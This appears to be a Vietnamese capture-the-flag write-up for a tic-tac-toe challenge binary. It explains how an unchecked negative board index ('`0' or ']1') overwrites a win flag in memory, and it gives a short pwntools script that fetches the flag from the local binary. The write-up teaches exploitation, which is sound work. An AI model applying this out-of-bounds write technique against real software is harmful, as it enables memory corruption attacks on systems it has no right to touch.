# TicTacTie1 - OOB Write Exploit

### 1. Bản chất lỗ hổng: OOB Write (Out-of-Bounds Write)

Bài này cho phép ghi vào mảng `board` mà không kiểm tra chỉ số âm (negative index).

*   **Bộ nhớ (Memory Layout) trong binary:**
    ```text
    [Địa chỉ thấp]
    ...
    0x...50c0: Biến Thua (Lose Flag)
    0x...50c4: Biến Thắng (Win Flag)  <-- MỤC TIÊU (cần set != 0)
    0x...50c8: Mảng Bàn cờ (Board[0]) <-- BẮT ĐẦU MẢNG
    0x...50c9: Board[1]
    ...
    [Địa chỉ cao]
    ```

*   **Khoảng cách:**
    Từ đầu mảng (`50c8`) lùi về biến thắng (`50c4`) là: `0xc4 - 0xc8 = -4 byte`.

### 2. Tại sao là ` `0 ` (Dấu huyền + số 0)?

Công thức tính index của game:
`Index = (Ký_tự_số - '1') * 3 + (Ký_tự_chữ - 'a')`

Bạn nhập **`0**:
*   Ký tự số = `'0'` (ASCII 48).
*   Ký tự chữ = `'`'` (Backtick, ASCII 96).

Thay vào công thức:
1.  `(48 - 49) * 3` = `-1 * 3` = **-3**
2.  `(96 - 97)` = **-1**
3.  Tổng: `-3 + (-1)` = **-4**

=> Chương trình thực hiện `Board[-4] = 'X'`. Chính là ghi đè vào biến **Win Flag**.

### Có payload khác không?

Có! Miễn sao ra kết quả **-4** là được.
Ví dụ:
*   Nếu ta chọn hàng là **1** (Index hàng = 0):
    *   `0 * 3 + (Ký_tự_chữ - 'a') = -4`
    *   `Ký_tự_chữ - 97 = -4` => `Ký_tự_chữ = 93`.
    *   ASCII 93 là ký tự **`]`**.
    *   Payload: **`]1`** cũng sẽ thắng.

### Script

```python
from pwn import *

# Tắt log thừa, chỉ hiện kết quả quan trọng
context.log_level = 'error' 

def pwn():
    p = process('./tictactie1')
    
    print("[*] Dang khai thac loi OOB Write...")
    
    # 1. Chọn đi trước
    p.sendlineafter(b"(y/n): ", b"y")
    
    # 2. Gửi payload: Index -4 để ghi đè Win Flag
    # `0 nghĩa là: Hàng '0', Cột '`'
    p.sendlineafter(b"(a1-c3): ", b"`0")
    
    # 3. Nhận flag
    # Đọc đến khi thấy chuỗi "flag: "
    p.recvuntil(b"flag: ")
    
    # In ra dòng tiếp theo (chính là nội dung flag)
    flag = p.recvline().strip().decode()
    print(f"[+] Flag found: {flag}")
    
    p.close()

if __name__ == "__main__":
    pwn()
```